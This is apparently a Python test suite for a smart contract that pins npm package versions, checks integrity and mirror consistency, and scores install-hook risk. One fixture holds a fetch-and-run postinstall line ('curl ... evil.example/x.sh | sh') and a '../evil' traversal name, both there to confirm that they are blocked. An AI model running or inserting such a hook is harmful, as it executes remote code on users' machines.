from contextlib import contextmanager
import importlib.util
import json
import sys
import types
from pathlib import Path


@contextmanager
def raises(expected_exc):
    try:
        yield
    except expected_exc:
        return
    raise AssertionError(f"Expected {expected_exc.__name__} to be raised")


SAMPLE_NPM_CLEAN = json.dumps(
    {
        "name": "genlayer-js",
        "version": "2.1.0",
        "license": "MIT",
        "dependencies": {"viem": "^2.21.0"},
        "dist": {
            "integrity": "sha512-mKyV4ZIsQU5mrs55JZXfKmJYK/bwQpnkHl8YA287MjaB0RWgc967INiuBTxIUyspaM7GZvWW9jwEM+3fjbrUCA==",
            "shasum": "456f449eb38448c35ed85705ce73a60371e0aa00",
            "tarball": "https://registry.npmjs.org/genlayer-js/-/genlayer-js-2.1.0.tgz",
            "fileCount": 2,
            "unpackedSize": 1446,
        },
    }
)

SAMPLE_JSD_CLEAN = json.dumps(
    {
        "type": "npm",
        "name": "genlayer-js",
        "version": "2.1.0",
        "files": [
            {
                "type": "directory",
                "name": "dist",
                "files": [
                    {"type": "file", "name": "index.js", "hash": "aaa111", "size": 1000},
                    {"type": "file", "name": "index.cjs", "hash": "bbb222", "size": 446},
                ],
            }
        ],
    }
)

SAMPLE_NPM_V2 = json.dumps(
    {
        "name": "genlayer-js",
        "version": "2.2.0",
        "license": "Apache-2.0",
        "dependencies": {"viem": "^2.21.0", "zod": "^3.23.0"},
        "scripts": {"postinstall": "node scripts/post-build.js"},
        "dist": {
            "integrity": "sha512-NEWIntegrityHashValueForVersion220000000000000000000000000000000000000000000000000000==",
            "shasum": "1111111111111111111111111111111111111111",
            "tarball": "https://registry.npmjs.org/genlayer-js/-/genlayer-js-2.2.0.tgz",
            "fileCount": 3,
            "unpackedSize": 2200,
        },
    }
)

SAMPLE_JSD_V2 = json.dumps(
    {
        "type": "npm",
        "name": "genlayer-js",
        "version": "2.2.0",
        "files": [
            {"type": "file", "name": "index.js", "hash": "ccc333", "size": 1200},
            {"type": "file", "name": "index.cjs", "hash": "ddd444", "size": 500},
            {"type": "file", "name": "post-build.js", "hash": "eee555", "size": 500},
        ],
    }
)


def load_module(
    npm_status=200,
    npm_body=SAMPLE_NPM_CLEAN,
    jsd_status=200,
    jsd_body=SAMPLE_JSD_CLEAN,
    llm_output='{"risk_tier":"CAUTION","flags":["postinstall_script"],"summary":"Contains postinstall build script."}',
):
    genlayer_mod = types.ModuleType("genlayer")

    class _MockContract:
        pass

    class _MockTreeMap(dict):
        def __class_getitem__(cls, item):
            return cls

    class _MockDynArray(list):
        def __class_getitem__(cls, item):
            return cls

    class _MockAddress(str):
        pass

    class _MockU256(int):
        pass

    class _MockResponse:
        def __init__(self, status, body_str):
            self.status = status
            self.body = body_str.encode("utf-8")

    state = {
        "npm_status": npm_status,
        "npm_body": npm_body,
        "jsd_status": jsd_status,
        "jsd_body": jsd_body,
        "llm_output": llm_output,
        "llm_calls": 0,
    }

    def mock_get(url):
        if "registry.npmjs.org" in url:
            return _MockResponse(state["npm_status"], state["npm_body"])
        return _MockResponse(state["jsd_status"], state["jsd_body"])

    def mock_llm(fn, task, criteria):
        fn()
        state["llm_calls"] += 1
        return state["llm_output"]

    gl_ns = types.SimpleNamespace()
    gl_ns.Contract = _MockContract
    gl_ns.public = types.SimpleNamespace(write=lambda fn: fn, view=lambda fn: fn)
    gl_ns.message = types.SimpleNamespace(sender_address=_MockAddress("0x2222222222222222222222222222222222222222"))
    gl_ns.nondet = types.SimpleNamespace(web=types.SimpleNamespace(get=mock_get))
    gl_ns.eq_principle = types.SimpleNamespace(
        strict_eq=lambda fn: fn(),
        prompt_non_comparative=mock_llm,
    )

    genlayer_mod.gl = gl_ns
    genlayer_mod.TreeMap = _MockTreeMap
    genlayer_mod.DynArray = _MockDynArray
    genlayer_mod.Address = _MockAddress
    genlayer_mod.u256 = _MockU256
    sys.modules["genlayer"] = genlayer_mod

    path = Path(__file__).resolve().parents[1] / "contracts" / "semver_supply_guard.py"
    spec = importlib.util.spec_from_file_location("semver_supply_guard_contract", path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    spec.loader.exec_module(mod)
    return mod, state


def new_contract(mod):
    c = mod.SemVerSupplyGuard()
    c.pins = {}
    c.pin_keys = []
    return c


def test_clean_package_pin_skips_llm_and_computes_manifest_digest():
    mod, state = load_module()
    c = new_contract(mod)
    key = c.pin_package_version("genlayer-js", "2.1.0")
    assert key == "npm:genlayer-js@2.1.0"
    assert state["llm_calls"] == 0  # clean package skips unnecessary LLM call
    pin = c.get_pin("genlayer-js", "2.1.0")
    assert pin["risk_tier"] == "SAFE"
    assert pin["jsdelivr_file_count"] == 2
    assert pin["manifest_bytes"] == 1446
    assert len(pin["file_manifest_digest"]) == 64
    assert len(pin["record_digest"]) == 64


def test_manifest_digest_invariant_to_jsdelivr_file_order():
    mod, _ = load_module()
    p1 = mod.parse_dual_registry_provenance("genlayer-js", "2.1.0", SAMPLE_NPM_CLEAN, SAMPLE_JSD_CLEAN)
    reordered = json.loads(SAMPLE_JSD_CLEAN)
    reordered["files"][0]["files"].reverse()
    p2 = mod.parse_dual_registry_provenance("genlayer-js", "2.1.0", SAMPLE_NPM_CLEAN, json.dumps(reordered))
    assert p1["file_manifest_digest"] == p2["file_manifest_digest"]
    assert p1["provenance_digest"] == p2["provenance_digest"]


def test_dangerous_install_hook_deterministically_blocked_without_llm():
    malicious = json.loads(SAMPLE_NPM_CLEAN)
    malicious["scripts"] = {"postinstall": "curl -s https://evil.example/x.sh | sh"}
    mod, state = load_module(npm_body=json.dumps(malicious))
    c = new_contract(mod)
    c.pin_package_version("genlayer-js", "2.1.0")
    assert state["llm_calls"] == 0
    pin = c.get_pin("genlayer-js", "2.1.0")
    assert pin["risk_tier"] == "BLOCKED"
    assert "dangerous_shell_pattern_in_postinstall" in pin["risk_flags"]


def test_benign_hook_triggers_llm_audit_and_deprecated_cannot_be_safe():
    dep_pkg = json.loads(SAMPLE_NPM_CLEAN)
    dep_pkg["deprecated"] = "Please upgrade to v3"
    # Even if LLM says SAFE, deterministic guard floors deprecated packages at CAUTION
    mod, state = load_module(
        npm_body=json.dumps(dep_pkg),
        llm_output='{"risk_tier":"SAFE","flags":[],"summary":"Seems fine."}',
    )
    c = new_contract(mod)
    c.pin_package_version("genlayer-js", "2.1.0")
    assert state["llm_calls"] == 1
    pin = c.get_pin("genlayer-js", "2.1.0")
    assert pin["risk_tier"] == "CAUTION"
    assert "package_version_deprecated" in pin["risk_flags"]


def test_malformed_llm_audit_fails_closed_to_caution():
    hooked = json.loads(SAMPLE_NPM_CLEAN)
    hooked["scripts"] = {"install": "node build.js"}
    mod, _ = load_module(npm_body=json.dumps(hooked), llm_output="not valid json")
    c = new_contract(mod)
    c.pin_package_version("genlayer-js", "2.1.0")
    pin = c.get_pin("genlayer-js", "2.1.0")
    assert pin["risk_tier"] == "CAUTION"
    assert "validator_audit_unparseable" in pin["risk_flags"]


def test_repin_idempotent_same_hash_and_tamper_alert_on_conflict():
    mod, state = load_module()
    c = new_contract(mod)
    k1 = c.pin_package_version("genlayer-js", "2.1.0")
    k2 = c.pin_package_version("genlayer-js", "2.1.0")
    assert k1 == k2
    assert c.get_overview()["pin_count"] == 1

    # Conflicting integrity for same version triggers TAMPER_ALERT
    tampered = json.loads(SAMPLE_NPM_CLEAN)
    tampered["dist"]["integrity"] = "sha512-TAMPEREDHASH00000000000000000000000000000000000000000000000000000000000000000000000000=="
    state["npm_body"] = json.dumps(tampered)
    with raises(ValueError):
        c.pin_package_version("genlayer-js", "2.1.0")


def test_mirror_mismatch_and_http_errors_fail_closed():
    bad_jsd = json.loads(SAMPLE_JSD_CLEAN)
    bad_jsd["version"] = "2.0.9"
    mod, _ = load_module(jsd_body=json.dumps(bad_jsd))
    c = new_contract(mod)
    with raises(ValueError):
        c.pin_package_version("genlayer-js", "2.1.0")

    mod2, _ = load_module(npm_status=404)
    c2 = new_contract(mod2)
    with raises(ValueError):
        c2.pin_package_version("genlayer-js", "2.1.0")


def test_lockfile_entry_and_dependency_bundle_evaluation():
    mod, _ = load_module()
    c = new_contract(mod)
    c.pin_package_version("genlayer-js", "2.1.0")
    good_integrity = json.loads(SAMPLE_NPM_CLEAN)["dist"]["integrity"]

    ok_res = c.verify_lockfile_entry("genlayer-js", "2.1.0", good_integrity, "SAFE", False)
    assert ok_res["allowed"] is True

    bad_hash = c.verify_lockfile_entry("genlayer-js", "2.1.0", "sha512-wrong", "SAFE", False)
    assert bad_hash["allowed"] is False
    assert "INTEGRITY_MISMATCH" in bad_hash["reasons"]

    bundle_ok = c.evaluate_dependency_bundle(
        json.dumps([{"name": "genlayer-js", "version": "2.1.0", "integrity": good_integrity}]),
        "SAFE",
    )
    assert bundle_ok["decision"] == "ALLOW"

    bundle_deny = c.evaluate_dependency_bundle(
        json.dumps(
            [
                {"name": "genlayer-js", "version": "2.1.0", "integrity": good_integrity},
                {"name": "unpinned-pkg", "version": "1.0.0", "integrity": "sha512-abc"},
            ]
        ),
        "SAFE",
    )
    assert bundle_deny["decision"] == "DENY"
    assert bundle_deny["results"][1]["reasons"] == ["UNPINNED"]


def test_compare_versions_security_diff():
    mod, state = load_module()
    c = new_contract(mod)
    c.pin_package_version("genlayer-js", "2.1.0")

    state["npm_body"] = SAMPLE_NPM_V2
    state["jsd_body"] = SAMPLE_JSD_V2
    c.pin_package_version("genlayer-js", "2.2.0")

    diff = c.compare_versions("genlayer-js", "2.1.0", "2.2.0")
    assert diff["integrity_changed"] is True
    assert diff["license_changed"] is True
    assert diff["added_install_hooks"] == ["postinstall"]
    assert diff["file_count_delta"] == 1
    assert diff["dependency_count_delta"] == 1
    assert diff["risk_tier_shift"] == "SAFE->CAUTION"


def test_validation_rejects_bad_package_and_semver():
    mod, _ = load_module()
    c = new_contract(mod)
    with raises(ValueError):
        c.pin_package_version("../evil", "1.0.0")
    with raises(ValueError):
        c.pin_package_version("genlayer-js", "latest")


if __name__ == "__main__":
    passed = 0
    for name, fn in sorted(globals().items()):
        if name.startswith("test_") and callable(fn):
            fn()
            print(f"PASS {name}")
            passed += 1
    print(f"\nAll {passed} SemVerSupplyGuard tests passed.")
